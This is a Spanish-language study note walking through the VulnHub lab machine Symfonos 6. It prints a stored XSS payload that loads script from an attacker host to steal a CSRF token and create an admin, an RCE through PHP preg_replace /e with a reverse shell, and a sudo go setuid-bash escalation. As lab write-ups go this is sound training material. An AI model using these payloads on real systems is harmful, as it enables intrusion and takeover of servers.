---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/symfonos-61,458/"
formato: máquina
leido: 
aliases:
  - VulnHub Symfonos 6
  - Symfonos 6
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-symfonos6

## De qué va

Máquina **Symfonos 6** de VulnHub (Linux, Media). Cadena **web → root** rica en web: **XSS almacenado en Flyspray** encadena un **CSRF** que crea un admin, una **API REST en Go** con `preg_replace /e` da RCE, y el root es **sudo go**.

## Cadena en una línea

`/flyspray` (**Flyspray 1.0-rc4**) → **XSS almacenado** en Real Name (EDB 41918) → `xss.js` roba el `csrftoken` del admin y hace **CSRF** para crear un admin (`hacker:12345678`) → login da cred `achilles:...` → SSH → repos de **Gitea** → **API REST en Go** (`/ls2o4g/v1.0`) con **JWT** → `PATCH /posts/N` cae en `preg_replace('/.*/e', $content, ...)` → **RCE** → reverse shell → `sudo /usr/local/go/bin/go run pwned.go` → `root`.

## Acceso — Flyspray XSS → CSRF admin

> **Técnica:** [[MOC - XSS]] · [[XSS almacenado - robo de token CSRF]] · [[XSS + CSRF - creación de admin]]
>
> 1. **Flyspray 1.0-rc4** XSS en Real Name: `"><script src="http://<ip>/xss.js"></script>`.
> 2. `xss.js` lee `csrftoken` del admin y autoenvía un form a `index.php?do=admin&area=newuser` creando `hacker:12345678` en el grupo admin.
> 3. Login como `hacker` → aparece la cred `achilles:h2sBr9gryBunKdF9`. `ssh achilles`.
> 4. **Confirma:** shell `achilles`.

^acceso

## RCE — API Go con preg_replace /e

> **Técnica:** [[Gitea - lectura de código fuente]] · [[API REST - análisis de código a RCE]] · [[preg_replace /e - PHP code eval]] · [[JWT - autenticación en API]]
>
> 1. En Gitea leo el código de la app `:5000` (Go/gin): ruta oculta `/ls2o4g/v1.0`. El blog PHP hace `preg_replace('/.*/e', $content, ...)` → el flag `/e` **evalúa PHP**.
> 2. JWT: `POST /auth/login` (`achilles:...`) → token. `PATCH /posts/1` con `{"text":"system('...base64 revshell...')"}`.
> 3. **Confirma:** reverse shell.

^rce

## Root — sudo go

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Sudo - abuso de binario permitido (GTFOBins)]] (go)
>
> 1. `sudo -l` → `NOPASSWD: /usr/local/go/bin/go`.
> 2. `pwned.go`: `exec.Command("chmod","u+s","/bin/bash").Run()` → `sudo /usr/local/go/bin/go run pwned.go`.
> 3. **Confirma:** `bash -p` → root; `/root/proof.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[XSS + CSRF - creación de admin]] · [[preg_replace /e - PHP code eval]] · [[Sudo - abuso de binario permitido (GTFOBins)]] (go) (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-symfonos6`)
- [ ] Candidato a zettel: **XSS → robo de CSRF token → acción forzada** (crear admin) — cuando hay token anti-CSRF, el XSS lo lee del DOM y arma el form igual. Enlace naranja arriba. Hermano de [[@vulnhub-myexpense]] (XSS fuerza acción).
- [ ] Candidato a zettel: **`preg_replace('/.../e', ...)`** — el modificador `/e` evalúa el reemplazo como PHP = RCE. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Sudo - abuso de binario permitido (GTFOBins)]]`): **`go run`** como vector de sudo.

## Notas

Box web denso: el **XSS no basta por el token CSRF**, así que `xss.js` lo **lee del DOM** y recién ahí dispara el form que crea el admin (mismo espíritu que [[@vulnhub-myexpense]]). El RCE sale de **leer el código en Gitea** y notar `preg_replace` con `/e`. El root es `sudo go run` (GTFOBins).
